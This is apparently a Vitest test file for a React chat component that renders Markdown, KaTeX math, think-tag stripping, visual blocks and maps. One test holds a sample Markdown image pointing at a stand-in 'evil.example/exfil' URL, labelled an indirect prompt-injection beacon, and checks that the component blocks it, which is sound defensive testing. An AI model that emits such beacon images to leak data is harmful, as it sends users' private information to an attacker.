import { act } from 'react';
import { createRoot, type Root } from 'react-dom/client';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import {
  RichMessageContent,
  normalizeMathDelimiters,
  splitRichSegments,
  stripThinkBlocks,
} from './RichMessageContent';

(globalThis as unknown as { IS_REACT_ACT_ENVIRONMENT: boolean }).IS_REACT_ACT_ENVIRONMENT = true;

describe('normalizeMathDelimiters', () => {
  it('converts \\(...\\) and \\[...\\] to $...$ and $$...$$ while leaving code blocks untouched', () => {
    const input = [
      'Inline math \\(\\theta_{t+1} = \\theta_t - \\eta \\nabla L\\) and display:',
      '\\[ P(H \\mid E) = \\frac{P(E \\mid H) P(H)}{P(E)} \\]',
      'Inline code `\\(not_math\\)` stays literal.',
      '```ts',
      'const literal = "\\[not_display_math\\]";',
      '```',
    ].join('\n');

    const normalized = normalizeMathDelimiters(input);
    expect(normalized).toContain('$\\theta_{t+1} = \\theta_t - \\eta \\nabla L$');
    expect(normalized).toContain('$$\nP(H \\mid E) = \\frac{P(E \\mid H) P(H)}{P(E)}\n$$');
    expect(normalized).toContain('`\\(not_math\\)`');
    expect(normalized).toContain('const literal = "\\[not_display_math\\]";');
  });
});

describe('RichMessageContent Markdown + KaTeX rendering', () => {
  let container: HTMLDivElement;
  let root: Root;

  beforeEach(() => {
    container = document.createElement('div');
    document.body.appendChild(container);
    root = createRoot(container);
  });

  afterEach(async () => {
    await act(async () => {
      root.unmount();
    });
    container.remove();
  });

  it('renders Markdown formatting (headings, lists, code) and KaTeX math (.katex) cleanly', async () => {
    const content = [
      '### Scaled Dot-Product Attention',
      '',
      'Consider **query** $Q$ and *key* \\(K\\):',
      '',
      '$$\\text{Attention}(Q, K, V) = \\text{softmax}\\left(\\frac{QK^T}{\\sqrt{d_k}}\\right) V$$',
      '',
      '- Scales dot products by `sqrt(d_k)`',
      '- Prevents softmax saturation',
    ].join('\n');

    await act(async () => {
      root.render(<RichMessageContent content={content} variant="assistant" />);
    });

    expect(container.querySelector('h3')?.textContent).toContain('Scaled Dot-Product Attention');
    expect(container.querySelector('strong')?.textContent).toBe('query');
    expect(container.querySelector('em')?.textContent).toBe('key');
    expect(container.querySelectorAll('li')).toHaveLength(2);
    expect(container.querySelector('code')?.textContent).toBe('sqrt(d_k)');
    expect(container.querySelectorAll('.katex').length).toBeGreaterThanOrEqual(3);
    expect(container.querySelector('.katex-display')).not.toBeNull();
  });

  it('strips <think> reasoning tags and splits valid, pending, and malformed epistemic-visual blocks', () => {
    expect(stripThinkBlocks('<think>hidden reasoning</think>\nVisible prose')).toBe('Visible prose');
    expect(stripThinkBlocks('Start prose <think>still thinking...')).toBe('Start prose ');

    const validAndBroken = [
      'Intro text',
      '```epistemic-visual',
      JSON.stringify({
        type: 'timeline',
        title: 'Milestones',
        events: [
          { dateLabel: '1763', title: 'Bayes', summary: 'Essay published.' },
          { dateLabel: '1812', title: 'Laplace', summary: 'Modern form.' },
        ],
      }),
      '```',
      '```epistemic-visual',
      '{ "type": "plot", "broken": true }',
      '```',
      'Outro text',
    ].join('\n');

    const segments = splitRichSegments(validAndBroken);
    expect(segments.map((s) => s.kind)).toEqual(['markdown', 'visual_block', 'markdown']);

    const streamingVisual = 'Intro\n```epistemic-visual\n{"type":"plot","title":"Halfway';
    const pendingSegments = splitRichSegments(streamingVisual);
    expect(pendingSegments.map((s) => s.kind)).toEqual(['markdown', 'visual_pending']);
  });

  it('renders offline Natural Earth vector MapBlock with markers and routes inside RichMessageContent', async () => {
    const mapMarkdown = [
      'Explore the Silk Road corridor:',
      '```epistemic-visual',
      JSON.stringify({
        type: 'map',
        title: 'Silk Road Corridor',
        region: 'eurasia',
        markers: [
          { label: "Chang'an", lon: 108.94, lat: 34.26, note: 'Eastern hub', emphasis: 'primary' },
          { label: 'Samarkand', lon: 66.96, lat: 39.65, note: 'Central hub', emphasis: 'primary' },
        ],
        routes: [
          {
            label: 'Overland',
            coordinates: [
              [108.94, 34.26],
              [66.96, 39.65],
            ],
            dashed: false,
            color: 'amber',
          },
        ],
      }),
      '```',
    ].join('\n');

    // Pre-warm lazy MapBlock module in Vitest so React.lazy resolves cleanly inside act()
    await import('./visuals/MapBlock');

    await act(async () => {
      root.render(<RichMessageContent content={mapMarkdown} variant="assistant" />);
    });
    await act(async () => {
      await new Promise((resolve) => setTimeout(resolve, 40));
    });

    const svg = container.querySelector('svg[role="img"][aria-label="Silk Road Corridor"]');
    expect(svg).not.toBeNull();
    expect(svg?.textContent).toContain("Chang'an");
    expect(svg?.textContent).toContain('Samarkand');
    expect(svg?.querySelectorAll('path').length).toBeGreaterThanOrEqual(3);
  });

  it('blocks remote Markdown images to prevent indirect prompt-injection beacons and gives duplicate-title plots unique SVG clipPath IDs', async () => {
    const plotJson = JSON.stringify({
      type: 'plot',
      title: 'Same Plot Title',
      xDomain: [-2, 2],
      series: [{ label: 'f(x)', expression: 'x^2', style: 'line', color: 'indigo' }],
    });
    const content = [
      'Check out ![secret beacon](https://evil.example/exfil?leak=123)',
      '```epistemic-visual',
      plotJson,
      '```',
      '```epistemic-visual',
      plotJson,
      '```',
    ].join('\n');

    await act(async () => {
      root.render(<RichMessageContent content={content} variant="assistant" />);
    });

    expect(container.querySelector('img')).toBeNull();
    expect(container.textContent).toContain('[External image blocked: secret beacon]');

    const clipPaths = Array.from(container.querySelectorAll('clipPath'));
    expect(clipPaths).toHaveLength(2);
    expect(clipPaths[0]?.id).toBeTruthy();
    expect(clipPaths[1]?.id).toBeTruthy();
    expect(clipPaths[0]?.id).not.toBe(clipPaths[1]?.id);
  });
});
